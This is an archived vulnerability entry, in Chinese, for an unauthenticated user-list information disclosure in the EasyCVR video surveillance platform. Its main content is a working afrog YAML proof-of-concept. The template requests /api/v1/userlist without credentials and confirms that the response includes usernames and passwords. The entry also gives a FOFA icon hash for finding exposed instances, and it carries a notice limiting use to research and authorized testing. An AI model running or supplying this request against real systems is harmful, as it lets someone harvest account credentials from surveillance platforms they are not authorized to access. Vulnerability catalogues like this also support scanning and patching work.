---
title: 'easycvr-userlist-info-disclosure: 视频监控汇聚平台 EasyCVR 用户信息泄漏'
cve: ''
severity: 高危
type: ''
vendor: ''
product: easycvr
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/easycvr-userlist-info-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/H10YI_TAPpBEYgG8awatcguszwXuOCgRKupP1Fd-8DKwnwqjwHwXRI8ffxUfQnhFO0ObsMi1INb2BEUkwSgE_xH9dJJ6LeWRK1E_BsUZmP0ukMjsBvpNjDRtVdyHB-Wy4TcNF7Dgb5zzOE-kwSsMsg
references:
- https://github.com/zan8in/wy876-POC/blob/main/EasyCVR%E8%A7%86%E9%A2%91%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0/EasyCVR%20%E8%A7%86%E9%A2%91%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8%E7%94%A8%E6%88%B7%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://blog.51cto.com/u_16230815/10150341
- https://www.cnblogs.com/easycvr/p/18422437
---

# easycvr-userlist-info-disclosure: 视频监控汇聚平台 EasyCVR 用户信息泄漏

> 数据来源：[BiuPoC](https://poc.biu.life/ti/H10YI_TAPpBEYgG8awatcguszwXuOCgRKupP1Fd-8DKwnwqjwHwXRI8ffxUfQnhFO0ObsMi1INb2BEUkwSgE_xH9dJJ6LeWRK1E_BsUZmP0ukMjsBvpNjDRtVdyHB-Wy4TcNF7Dgb5zzOE-kwSsMsg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：easycvr
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: icon_hash="458134656"

## PoC

```yaml
id: easycvr-userlist-info-disclosure

info:
  name: 视频监控汇聚平台 EasyCVR 用户信息泄漏
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: icon_hash="458134656"
  tags: easycvr,disclosure
  created: 2023/10/11

rules:
  r0:
    request:
      method: GET
      path: /api/v1/userlist?pageindex=0&pagesize=10
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"count":') &&
      response.body.bcontains(b'"data":') &&
      response.body.bcontains(b'"ID":') &&
      response.body.bcontains(b'"Name":') &&
      response.body.bcontains(b'"Username":') &&
      response.body.bcontains(b'"Password":') &&
      response.body.bcontains(b'"CreateAt":')
expression: r0()
```

独立文件：[`pocs/2025/2025_easycvr-userlist-info-disclosure-视频监控汇聚平台-easycvr-用户信息泄漏.yaml`](../../pocs/2025/2025_easycvr-userlist-info-disclosure-视频监控汇聚平台-easycvr-用户信息泄漏.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/easycvr-userlist-info-disclosure.yaml
- https://github.com/zan8in/wy876-POC/blob/main/EasyCVR%E8%A7%86%E9%A2%91%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0/EasyCVR%20%E8%A7%86%E9%A2%91%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8%E7%94%A8%E6%88%B7%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://blog.51cto.com/u_16230815/10150341
- https://www.cnblogs.com/easycvr/p/18422437
